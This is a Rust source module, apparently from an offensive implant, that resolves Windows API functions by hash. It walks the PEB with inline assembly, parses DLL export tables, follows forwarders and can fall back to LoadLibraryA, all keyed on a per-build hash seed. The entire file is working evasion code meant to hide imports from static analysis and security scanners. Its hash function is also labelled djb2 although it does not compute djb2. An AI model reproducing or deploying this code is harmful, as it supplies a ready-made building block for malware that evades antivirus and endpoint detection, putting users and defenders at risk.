use core::ffi::c_void;
use std::ptr;

include!(concat!(env!("OUT_DIR"), "/hash_seed.rs"));

pub const fn djb2(input: &[u8]) -> u32 {
    let mut hash: u32 = HASH_SEED;
    let mut i = 0;
    while i < input.len() {
        hash = hash.wrapping_mul(31).wrapping_add(input[i] as u32);
        i += 1;
    }
    hash
}

#[macro_export]
macro_rules! api_hash {
    ($name:expr) => {
        $crate::evasion::api_resolve::djb2($name.as_bytes())
    };
}

#[repr(C)]
struct PEB {
    _reserved1: [u8; 2],
    being_debugged: u8,
    _reserved2: u8,
    _reserved3: [*mut c_void; 2],
    ldr: *mut PEB_LDR_DATA,
}

#[repr(C)]
struct PEB_LDR_DATA {
    _reserved: [u8; 8],
    _reserved2: [*mut c_void; 3],
    in_memory_order_module_list: LIST_ENTRY,
}

#[repr(C)]
struct LIST_ENTRY {
    flink: *mut LIST_ENTRY,
    blink: *mut LIST_ENTRY,
}

#[repr(C)]
struct LDR_DATA_TABLE_ENTRY {
    in_load_order_links: LIST_ENTRY,
    in_memory_order_links: LIST_ENTRY,
    in_init_order_links: LIST_ENTRY,
    dll_base: *mut c_void,
    entry_point: *mut c_void,
    size_of_image: u32,
    full_dll_name: UNICODE_STRING,
    base_dll_name: UNICODE_STRING,
}

#[repr(C)]
struct UNICODE_STRING {
    length: u16,
    maximum_length: u16,
    buffer: *mut u16,
}

#[repr(C)]
struct IMAGE_DOS_HEADER {
    e_magic: u16,
    _pad: [u16; 29],
    e_lfanew: i32,
}

#[repr(C)]
struct IMAGE_NT_HEADERS64 {
    signature: u32,
    file_header: IMAGE_FILE_HEADER,
    optional_header: IMAGE_OPTIONAL_HEADER64,
}

#[repr(C)]
struct IMAGE_FILE_HEADER {
    machine: u16,
    number_of_sections: u16,
    time_date_stamp: u32,
    pointer_to_symbol_table: u32,
    number_of_symbols: u32,
    size_of_optional_header: u16,
    characteristics: u16,
}

#[repr(C)]
struct IMAGE_OPTIONAL_HEADER64 {
    magic: u16,
    _pad: [u8; 110],
    data_directory: [IMAGE_DATA_DIRECTORY; 16],
}

#[repr(C)]
#[derive(Copy, Clone)]
struct IMAGE_DATA_DIRECTORY {
    virtual_address: u32,
    size: u32,
}

#[repr(C)]
struct IMAGE_EXPORT_DIRECTORY {
    characteristics: u32,
    time_date_stamp: u32,
    major_version: u16,
    minor_version: u16,
    name: u32,
    base: u32,
    number_of_functions: u32,
    number_of_names: u32,
    address_of_functions: u32,
    address_of_names: u32,
    address_of_name_ordinals: u32,
}

#[cfg(target_arch = "x86_64")]
unsafe fn get_peb() -> *mut PEB {
    let teb: *const u8;
    core::arch::asm!(
        "mov {}, gs:[0x30]",
        out(reg) teb,
        options(nostack, nomem, preserves_flags),
    );
    *(teb.add(0x60) as *const *mut PEB)
}

pub unsafe fn get_module_by_hash(module_hash: u32) -> Option<*mut c_void> {
    let peb = get_peb();
    if peb.is_null() {
        return None;
    }

    let ldr = (*peb).ldr;
    if ldr.is_null() {
        return None;
    }

    let list_head = &(*ldr).in_memory_order_module_list as *const LIST_ENTRY;
    let mut current = (*list_head).flink;

    while current != list_head as *mut LIST_ENTRY {
        let entry = (current as *const u8).sub(0x10) as *const LDR_DATA_TABLE_ENTRY;
        let name = &(*entry).base_dll_name;

        if name.length > 0 && !name.buffer.is_null() {
            let name_len = (name.length / 2) as usize;
            let mut name_bytes = Vec::with_capacity(name_len);
            for i in 0..name_len {
                let ch = *name.buffer.add(i) as u8;
                name_bytes.push(ch.to_ascii_lowercase());
            }

            if djb2(&name_bytes) == module_hash {
                return Some((*entry).dll_base);
            }
        }

        current = (*current).flink;
    }

    None
}

const MAX_FORWARD_DEPTH: u32 = 5;

unsafe fn resolve_export_internal(
    module_base: *mut c_void,
    function_hash: u32,
    follow_forwarders: bool,
    depth: u32,
) -> Option<*mut c_void> {
    if depth > MAX_FORWARD_DEPTH {
        return None;
    }

    let base = module_base as *const u8;

    let dos = base as *const IMAGE_DOS_HEADER;
    if (*dos).e_magic != 0x5A4D {
        return None;
    }

    let nt = base.offset((*dos).e_lfanew as isize) as *const IMAGE_NT_HEADERS64;
    if (*nt).signature != 0x4550 {
        return None;
    }

    let export_data_dir = (*nt).optional_header.data_directory[0];
    let export_dir_rva = export_data_dir.virtual_address;
    let export_dir_size = export_data_dir.size;
    if export_dir_rva == 0 {
        return None;
    }

    let export_dir = base.add(export_dir_rva as usize) as *const IMAGE_EXPORT_DIRECTORY;
    let names = base.add((*export_dir).address_of_names as usize) as *const u32;
    let ordinals = base.add((*export_dir).address_of_name_ordinals as usize) as *const u16;
    let functions = base.add((*export_dir).address_of_functions as usize) as *const u32;

    for i in 0..(*export_dir).number_of_names {
        let name_rva = *names.add(i as usize);
        let name_ptr = base.add(name_rva as usize);

        let mut name_bytes = Vec::new();
        let mut j = 0;
        loop {
            let ch = *name_ptr.add(j);
            if ch == 0 {
                break;
            }
            name_bytes.push(ch);
            j += 1;
        }

        if djb2(&name_bytes) == function_hash {
            let ordinal = *ordinals.add(i as usize) as usize;
            let func_rva = *functions.add(ordinal);

            let is_forwarded = func_rva >= export_dir_rva
                && func_rva < export_dir_rva + export_dir_size;

            if !is_forwarded {
                return Some(base.add(func_rva as usize) as *mut c_void);
            }

            if !follow_forwarders {
                return None;
            }

            let fwd_ptr = base.add(func_rva as usize);
            let mut fwd_bytes = Vec::new();
            let mut k = 0;
            loop {
                let ch = *fwd_ptr.add(k);
                if ch == 0 {
                    break;
                }
                fwd_bytes.push(ch);
                k += 1;
            }

            let dot_pos = match fwd_bytes.iter().position(|&b| b == b'.') {
                Some(p) => p,
                None => return None,
            };
            let dll_name_raw = &fwd_bytes[..dot_pos];
            let func_name = &fwd_bytes[dot_pos + 1..];

            if func_name.is_empty() {
                return None;
            }

            let mut mod_name = Vec::with_capacity(dll_name_raw.len() + 4);
            for &b in dll_name_raw {
                mod_name.push(b.to_ascii_lowercase());
            }
            mod_name.extend_from_slice(b".dll");
            let mod_hash = djb2(&mod_name);

            let target_func_hash = djb2(func_name);

            let target_module = get_module_by_hash(mod_hash).or_else(|| {
                const K32_HASH: u32 = djb2(b"kernel32.dll");
                let k32 = get_module_by_hash(K32_HASH)?;
                const LLA_HASH: u32 = djb2(b"LoadLibraryA");
                let lla_ptr = resolve_export_internal(k32, LLA_HASH, false, depth + 1)?;

                type FnLoadLibraryA = unsafe extern "system" fn(*const u8) -> *mut c_void;
                let load_library_a: FnLoadLibraryA = core::mem::transmute(lla_ptr);

                let mut dll_cstr = Vec::with_capacity(mod_name.len() + 1);
                dll_cstr.extend_from_slice(&mod_name);
                dll_cstr.push(0);

                let h = load_library_a(dll_cstr.as_ptr());
                if h.is_null() { None } else { Some(h) }
            })?;

            return resolve_export_internal(
                target_module,
                target_func_hash,
                true,
                depth + 1,
            );
        }
    }

    None
}

pub unsafe fn get_export_by_hash(
    module_base: *mut c_void,
    function_hash: u32,
) -> Option<*mut c_void> {
    resolve_export_internal(module_base, function_hash, true, 0)
}

pub unsafe fn get_export_by_hash_no_forward(
    module_base: *mut c_void,
    function_hash: u32,
) -> Option<*mut c_void> {
    resolve_export_internal(module_base, function_hash, false, 0)
}

pub unsafe fn resolve(module_hash: u32, function_hash: u32) -> Option<*mut c_void> {
    let module = get_module_by_hash(module_hash)?;
    get_export_by_hash(module, function_hash)
}
